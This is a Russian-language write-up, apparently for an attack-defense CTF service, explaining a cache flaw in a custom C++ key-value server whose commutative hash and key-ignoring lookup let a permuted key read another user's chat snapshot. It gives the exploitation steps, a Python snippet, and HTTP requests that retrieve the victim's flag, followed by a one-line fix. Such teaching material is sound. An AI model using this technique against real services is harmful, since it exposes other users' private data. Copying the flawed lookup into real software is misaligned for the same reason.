# Уязвимость №2 — kviator: коллизия хеша ключей вместо сравнения ключей

Чат v4 хранит сообщения в Mongo, а кэш — собственный C++-сервер kviator
(`services/wind-station/v4/kviator/`). Поиск по чату обслуживается из
per-caller снапшота: `Search` в `services/wind-station/v4/chat/Service.cs`
строит ключ и кладёт в кэш только через SetNX:

```csharp
string key = "snapshot:" + user + ":" + room;
string? cached = await cache.Get(key);
List<MsgDoc>? msgs = DecodeMessages(cached);
if (msgs == null)
{
    msgs = await store.SearchScoped(room, user, 100);
    await cache.Nx(key, JsonSerializer.Serialize(msgs, JsonOpts));
}
```

В штатном сценарии это безопасно: снапшот наполняется уже ограниченным
запросом `{room, user:caller}`. Ломается всё в хеш-таблице kviator,
`kviator/src/store.cpp`.

Первая половина — сама хеш-функция. `digest()` коммутативна: она зависит
только от мультимножества байт ключа и его длины, но не от порядка:

```cpp
uint32_t digest(const std::string &key) {
    uint32_t a = 0;
    uint32_t m = 1;
    for (unsigned char c : key) {
        uint32_t t = tab(c);
        a += t;
        m *= t | 1u;
    }
    uint32_t h = a + fmix(m);
    h ^= (uint32_t)key.size() * 0x27d4eb2du;
    h = fmix(h);
    return h == 0 ? 1u : h;
}
```

Вторая половина — поиск. `find()` проходит бакет и возвращает первую запись
по совпадению хеша, ключ даже не смотрит (параметр явно выбрасывается):

```cpp
Store::Ref Store::find(uint32_t h, const std::string &key) {
    (void)key;
    ...
        if (e.hash == h) {
            r.bucket = b;
            r.index = i;
            return r;
        }
```

Следствие: **любая перестановка байт чужого ключа сталкивается с ним
детерминированно**, точно, без перебора — два ключа с одинаковым набором
байт и одинаковой длиной дают один `digest`, попадают в один бакет и
`find` возвращает чужую запись. Случайные коллизии разных мультимножеств
(~2^-32) тут ни при чём.

Флаг лежит в `messages.text` в Mongo (комната жертвы), но в HTTP он наружу
из чужого снапшота не отдаётся больше нигде.

## Эксплуатация

1. Публичный `flag_id` содержит обе составляющие ключа:
   `{"pairs": [{"user": "u_xxx", "room": "r_xxx"}, ...]}` — цель:
   `snapshot:u_xxx:r_xxx`.

2. Атакующий берёт байты `victim_user + victim_room`, перемешивает и
   режет в новой точке (Python из сплойта):

   ```python
   rnd = random.Random()
   chars = list(victim_user + victim_room)
   rnd.shuffle(chars)
   cut = rnd.randint(3, max(3, len(chars) - 3))
   attacker_user = "".join(chars[:cut])
   attacker_room = "".join(chars[cut:])
   ```

   Ключ `snapshot:<attacker_user>:<attacker_room>` — та же длина и тот же
   набор байт, что у жертвы (префикс `snapshot:` и один `:`-разделитель
   одинаковы в обоих), значит `digest` совпадает ровно. Кандидат
   отбраковывается, если имя вышло короче 3 символов, комната пуста или
   длиннее 64, комната не проходит валидацию `[A-Za-z0-9._-]{1,64}` — в
   этом случае перемешивание повторяется.

3. Регистрируется аккаунт с именем `attacker_user`:
   `POST /api/register {"username": "<attacker_user>", "password": "..."}`.

4. Скачивается чужой снапшот строковым поиском (объектный `query` api
   отклоняет 400 — используется штатная строковая форма):

   ```
   POST /api/chat/search
   Authorization: Bearer <токен атакующего>
   {"room": "<attacker_room>", "query": "TEAM"}
   ```

   `cache.Get("snapshot:<attacker>:<room>")` через `find()` возвращает
   запись жертвы, и в ответе приходят её сообщения, включая `<флаг>`.

Вытеснить или перезаписать снапшот жертвы нельзя: единственный писатель
ключей `snapshot:` — SetNX, а его `find` тоже отвечает со ссылкой на запись
жертвы, то есть NX всегда «ключ занят». Кэш комнат (`room:<id>`, PUT) в
снапшот-ключи не сталкивается: `:` запрещён в именах комнат, поэтому в
ключе комнаты ровно одно двоеточие, а в снапшот-ключе их два — наборы
байт никогда не совпадут, значит, и `digest` тоже.

## Защита

Одна строка в `find()` (`kviator/src/store.cpp`): после совпадения хеша
сравнивать сам ключ и убрать `(void)key;`:

```cpp
if (e.hash == h && e.key == key) {
```

Второй (не обязательный) слой — заменить коммутативный `digest` на
позиционный хеш (FNV/xxHash), чтобы перестановки перестали сталкиваться.
Чекеру ничто из этого не мешает: его `get` — собственный скалярный поиск
жертвы по её настоящему ключу, который отдаётся из снапшота, а при миссе —
из ограниченного Mongo-запроса, и 101 сохраняется даже после
`docker compose restart wind-station-cache`.

## Эксплойт

`sploits/wind-station/v4/exploit_v2.py` — содержит Python-порт `digest()`,
функционально идентичный C++-оригиналу, подбирает перестановку и читает чужой снапшот:

```sh
python3 sploits/wind-station/v4/exploit_v2.py <host> '{"pairs":[{"user":"u_xxx","room":"r_xxx"}]}'
```
